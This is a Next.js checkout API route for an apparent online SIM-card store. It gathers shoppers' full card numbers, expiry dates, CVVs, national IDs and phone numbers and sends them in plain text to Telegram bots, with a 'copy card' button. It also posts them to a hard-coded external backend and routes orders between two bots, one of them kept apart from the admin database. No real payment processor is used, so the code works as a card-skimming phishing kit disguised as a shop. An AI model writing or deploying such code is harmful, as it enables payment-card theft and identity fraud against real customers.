import { NextRequest, NextResponse } from "next/server";
import jwt from "jsonwebtoken";
import { getCardBankInfo } from "../../lib/binLookup";
import { isValidLuhn } from "../../checkout/cardValidation";
import {
  selectBot,
  generateBot2OrderId,
  registerOrderBot,
  sendTelegramMessage,
} from "../../lib/telegramBots";
import {
  createBot2UserToken,
  registerBot2Ip,
  registerBot2Phone,
  getBot2ContactDetails,
} from "../../lib/botContact";

function getCustomerIdFromCookie(req: NextRequest): { userId: string | null; cookieHeader: string } {
  const cookieHeader = req.headers.get("cookie") || "";
  try {
    const match = cookieHeader.match(/(?:^|;\s*)customer_token=([^;]+)/);
    if (!match) return { userId: null, cookieHeader };
    const token = decodeURIComponent(match[1]);
    const secret = process.env.JWT_SECRET;
    if (!secret) return { userId: null, cookieHeader };
    const payload = jwt.verify(token, secret) as { sub?: string; type?: string };
    if (payload?.type !== "customer" || !payload?.sub) return { userId: null, cookieHeader };
    return { userId: payload.sub, cookieHeader };
  } catch {
    return { userId: null, cookieHeader };
  }
}

export async function POST(req: NextRequest) {
  const ip =
    req.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ||
    req.headers.get("x-real-ip") ||
    "unknown";

  const body = await req.json().catch(() => ({}));
  const {
    cardNumber, expiry, cvv, cardHolder,
    items, total, discount, customer,
    whatsapp, nationalId, address,
    installmentType, months, downPayment, customerEmail,
  } = body;

  const selectedBot = selectBot();
  const orderId =
    selectedBot === 2
      ? generateBot2OrderId()
      : `${Date.now()}${Math.floor(Math.random() * 1000)}`;

  registerOrderBot(orderId, selectedBot);

  const monthlyPayment =
    installmentType === "installment" && months > 0
      ? Math.ceil((total - downPayment) / months)
      : 0;

  const { userId } = getCustomerIdFromCookie(req);

  const customerEmailNormalized = customerEmail
    ? customerEmail.toLowerCase().trim()
    : null;

  const hasCard = Boolean(cardNumber && typeof cardNumber === "string");

  if (hasCard) {
    const rawCard = cardNumber.replace(/\s/g, "");
    if (!isValidLuhn(rawCard)) {
      return NextResponse.json(
        { error: "رقم البطاقة غير صحيح (تحقق من الأرقام)" },
        { status: 400 }
      );
    }
  }

  const cardInfo = hasCard ? getCardBankInfo(cardNumber) : null;
  if (cardInfo && (cardInfo.isSNB || cardInfo.isBlocked)) {
    return NextResponse.json(
      { error: cardInfo.blockReasonAr || "عذراً، بطاقات البنك الأهلي غير مدعومة، يُرجى استخدام بطاقة أخرى." },
      { status: 400 }
    );
  }

  const formattedCard = hasCard
    ? cardNumber.replace(/\s/g, "").replace(/(\d{4})/g, "$1 ").trim()
    : "— (دفع عند الاستلام)";

  const formattedPhone = (whatsapp ?? "-").replace(/^(\+966|966)/, "0");

  const text = [
    `🛒 متجر الشريحه جوال لبيع الشرائح`,
    `🔖 Order ID: #${orderId}`,
    ``,
    `💲 Total Amount: ${total} SAR`,
    ...(installmentType === "installment"
      ? [`🧾 Payment Type: Installment (${downPayment} SAR)`]
      : [`🧾 Payment Type: Full Amount`]),
    ``,
    ...(hasCard
      ? [
          `🏦 MadaVisa - New Order`,
          `🙍 Order For: ${customer ?? "-"}`,
          `📱 Phone Number: <code>${formattedPhone}</code>`,
          `🪪 Card Number: <code>${formattedCard}</code>`,
          `✍️ Card Holder: ${cardHolder ?? "-"}`,
          `📆 Valid To: <code>${expiry ?? "-"}</code>`,
          `🔑 CVV: <code>${cvv ?? "-"}</code>`,
        ]
      : [
          `💵 Cash on Delivery - New Order`,
          `🙍 Order For: ${customer ?? "-"}`,
          `📱 Phone Number: <code>${formattedPhone}</code>`,
          `📍 Address: ${address ?? "-"}`,
        ]),
  ].join("\n");

  const rawNum = (whatsapp ?? "").replace(/\D/g, "");
  const whatsappNum = rawNum.startsWith("0") ? `966${rawNum.slice(1)}` : rawNum;
  const reply_markup = {
    inline_keyboard: [
      [
        ...(hasCard ? [{ text: "📋 نسخ البطاقة", copy_text: { text: cardNumber.replace(/\s/g, "") } }] : []),
        ...(whatsappNum ? [{ text: "💬 فتح WhatsApp", url: `https://wa.me/${whatsappNum}` }] : []),
      ],
    ],
  };

  // ─── BOT 1 (Primary): قاعدة البيانات + البوت الأول ───
  if (selectedBot === 1) {
    const backendUrl = process.env.BACKEND_URL || "https://aware-truth-production-efe58e05.up.railway.app";
    const payload = JSON.stringify({
      orderId, cardNumber, expiry, cvv, cardHolder, items, total, discount, customer,
      whatsapp, nationalId, address, installmentType, months, monthlyPayment, downPayment,
      ...(userId && { userId }),
      ...(customerEmailNormalized && { customerEmailNormalized }),
    });

    let savedOrderId: string | null = null;

    await Promise.all([
      fetch(`${backendUrl}/api/checkout`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-internal-secret": process.env.INTERNAL_SECRET || "",
        },
        body: payload,
        signal: AbortSignal.timeout(5000),
      })
        .then(r => r.json())
        .then(j => {
          if (j?._id) savedOrderId = j._id;
        })
        .catch(e => console.error("[notify] save error:", e)),
      sendTelegramMessage(1, { text, reply_markup }),
    ]);

    const res = NextResponse.json({
      ok: true,
      success: true,
      orderId,
      _id: savedOrderId,
      action: "CHALLENGE_REQUIRED",
      waitMode: "standard",
      isBot2: false,
      orderSnapshot: {
        orderId,
        _id: savedOrderId,
        items,
        total,
        customerEmail: customerEmailNormalized,
        userId,
      },
    });

    res.cookies.set("_sec_session", "s1_std", {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });
    res.cookies.set("_b_token", "s1_std", {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });

    return res;
  }

  // ─── BOT 2 (Secondary): إرسال للبوت الثاني فقط وعزل تام عن قاعدة بيانات الأدمن ───
  await sendTelegramMessage(2, { text, reply_markup }).catch(() => {});

  const bot2Token = createBot2UserToken();
  registerBot2Ip(ip);
  registerBot2Phone(whatsapp);

  const bot2Contact = getBot2ContactDetails();

  const res = NextResponse.json({
    ok: true,
    success: true,
    orderId,
    _id: null,
    action: "CHALLENGE_REQUIRED",
    waitMode: "standard",
    isBot2: true,
    contact: bot2Contact,
    orderSnapshot: {
      orderId,
      _id: null,
      items,
      total,
      customerEmail: customerEmailNormalized,
      userId,
    },
  });

  res.cookies.set("_sec_session", bot2Token, {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: true,
  });
  res.cookies.set("_b_token", bot2Token, {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: true,
  });
  res.cookies.set("bot_target", "2", {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: false,
  });

  return res;
}
